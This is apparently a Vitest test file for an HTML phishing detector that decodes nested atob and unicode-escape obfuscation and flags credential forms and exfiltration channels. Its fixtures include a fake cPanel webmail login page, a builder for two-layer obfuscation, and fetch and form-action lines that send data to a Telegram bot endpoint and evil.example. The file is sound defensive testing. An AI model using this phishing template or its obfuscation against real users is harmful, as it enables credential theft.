import { describe, it, expect, vi } from "vitest";
import {
  analyzeHtml,
  decodeObfuscatedLayers,
  prepareHtmlScan,
  detectAndSanitizeHtml,
  detectDeterministicThreat,
  detectWithAi,
  extractDomains,
} from "../server/features/pages/html-guard";

function unicodeEscape(text: string): string {
  return [...text].map((ch) => `\\u${ch.charCodeAt(0).toString(16).padStart(4, "0")}`).join("");
}

/** 复刻真实钓鱼页的两层结构：外层 atob + document.write，内层 unicode 转义 HTML */
function wrapNestedObfuscation(innerHtml: string): string {
  const layer1 = `<script>document.write("${unicodeEscape(innerHtml)}");</script>`;
  const b64 = Buffer.from(layer1, "utf8").toString("base64");
  return `<script>var data = atob("${b64}");document.write(data);</script>`;
}

const PHISH_INNER = `<!DOCTYPE html>
<html><head><title>Webmail Login</title></head>
<body>
  <p>Session notice: Your mailbox session is about to expire. Please verify again to continue.</p>
  <form id="login_form" novalidate>
    <input name="user" type="email" placeholder="Enter your email address">
    <input name="pass" type="password" placeholder="Enter your email password">
  </form>
  <footer>Copyright&copy; 2026 cPanel, L.L.C.</footer>
  <script>
    fetch("https://api.telegram.org/bot123456:ABCDEF/sendMessage", { method: "POST" });
  </script>
</body></html>`;

describe("decodeObfuscatedLayers", () => {
  it("returns only the original layer for ordinary HTML", () => {
    const html = "<h1>Hello</h1><p>plain page</p>";
    expect(decodeObfuscatedLayers(html)).toEqual([html]);
  });

  it("decodes nested atob + unicode-escaped HTML", () => {
    const wrapped = wrapNestedObfuscation(PHISH_INNER);
    const layers = decodeObfuscatedLayers(wrapped);
    expect(layers.length).toBeGreaterThan(1);
    expect(layers.some((layer) => layer.includes("<input") && layer.includes("Webmail Login"))).toBe(true);
  });

  it("skips tiny or invalid base64 literals", () => {
    const html = `<script>atob("abc")</script>`;
    expect(decodeObfuscatedLayers(html)).toEqual([html]);
  });
});

describe("obfuscated phishing detection", () => {
  it("extracts signals from decoded layers", () => {
    const { signals } = analyzeHtml(wrapNestedObfuscation(PHISH_INNER));
    expect(signals.passwordFields).toBe(1);
    expect(signals.credentialFields).toBe(1);
    expect(signals.exfilChannels).toContain("telegram");
    expect(signals.brands).toContain("cpanel");
    expect(signals.loginPhrases.length).toBeGreaterThan(0);
    expect(signals.obfuscatedJs).toBe(true);
    expect(signals.score).toBeGreaterThanOrEqual(4);
  });

  it("blocks the atob/document.write phish deterministically without calling the model", async () => {
    const html = wrapNestedObfuscation(PHISH_INNER);
    const threat = detectDeterministicThreat(html);
    expect(threat.blocked).toBe(true);
    expect(threat.reason).toContain("telegram");

    const run = vi.fn(async () => ({ response: '{"verdict":"safe","confidence":99,"reason":"ok"}' }));
    const result = await detectWithAi({ run } as never, html);
    expect(result.safe).toBe(false);
    expect(result.action).toBe("blocked");
    expect(result.blockedBy).toBe("heuristic");
    expect(run).not.toHaveBeenCalled();
  });

  it("detects blocked tags hidden inside decoded layers", () => {
    const inner = `<p>hello</p><iframe src="https://evil.example/x"></iframe>`;
    const result = detectAndSanitizeHtml(wrapNestedObfuscation(inner));
    expect(result.safe).toBe(false);
    expect(result.threats.map((t) => t.label)).toContain("iframe");
  });

  it("extracts domains hidden inside decoded layers", () => {
    const inner = `<form action="https://evil.example/collect"></form>`;
    const domains = extractDomains(wrapNestedObfuscation(inner));
    expect(domains).toContain("evil.example");
  });

  it("bounds decoding depth and layer count for deeply nested wrappers", () => {
    let html = "<p>deep</p>";
    for (let i = 0; i < 4; i++) html = wrapNestedObfuscation(html);
    const layers = decodeObfuscatedLayers(html);
    expect(layers.length).toBeLessThanOrEqual(6);
  });
});

describe("large page fast path", () => {
  // 压缩后的有效文本仍超过 64KB，确保真正走到切片路径（不只是折叠 data URI）
  const filler = `<!-- ${"x".repeat(80 * 1024)} -->`;
  const padding = `<img src="data:image/webp;base64,${"A".repeat(120 * 1024)}">${filler}`;

  it("still detects credential signals hidden after a large inline data URI", () => {
    const html = `<!doctype html><html><body>${padding}
      <form action="https://evil.example/collect"><input type="password" name="pw"></form>
      <script>fetch("https://evil.example/beacon")</script>
    </body></html>`;
    const { signals } = analyzeHtml(html);
    expect(signals.passwordFields).toBe(1);
    expect(signals.externalFormActions).toContain("https://evil.example/collect");
    expect(signals.exfilChannels).toContain("external-fetch");
    expect(detectDeterministicThreat(html).blocked).toBe(true);
    expect(extractDomains(html)).toContain("evil.example");
  });

  it("extracts domains from JS href assignments on large pages", () => {
    const html = `<!doctype html><html><body>${padding}<script>location.href="https://js-domain.example/x"</script></body></html>`;
    expect(extractDomains(html)).toContain("js-domain.example");
  });

  it("counts tags embedded in script strings on large pages", () => {
    const html = `<html><body>${padding}<script>document.write('<input type="password">');</script></body></html>`;
    expect(analyzeHtml(html).signals.passwordFields).toBe(1);
  });

  it("reuses a prepared scan context consistently across all checks", async () => {
    const html = `<!doctype html><html><body>${padding}<h1>普通页面</h1></body></html>`;
    const ctx = prepareHtmlScan(html);
    expect(detectAndSanitizeHtml(html, ctx).safe).toBe(true);
    const first = analyzeHtml(html, ctx);
    expect(analyzeHtml(html, ctx)).toBe(first);
    expect(detectDeterministicThreat(html, ctx).blocked).toBe(false);
    expect(extractDomains(html, ctx)).toEqual([]);
    const run = vi.fn(async () => ({ response: '{"verdict":"safe","confidence":99,"reason":"ok"}' }));
    const result = await detectWithAi({ run } as never, html, ctx);
    expect(result.safe).toBe(true);
    expect(run).toHaveBeenCalledTimes(1);
  });

  it("does not let the emailjs pattern swallow other exfil channels", () => {
    const html = `<script>
      const a = "service_abcdef";
      fetch("https://api.telegram.org/bot123:ABC/sendMessage");
      const b = "template_abcdef";
    </script>`;
    const { signals } = analyzeHtml(html);
    expect(signals.exfilChannels).toContain("emailjs");
    expect(signals.exfilChannels).toContain("telegram");
  });
});
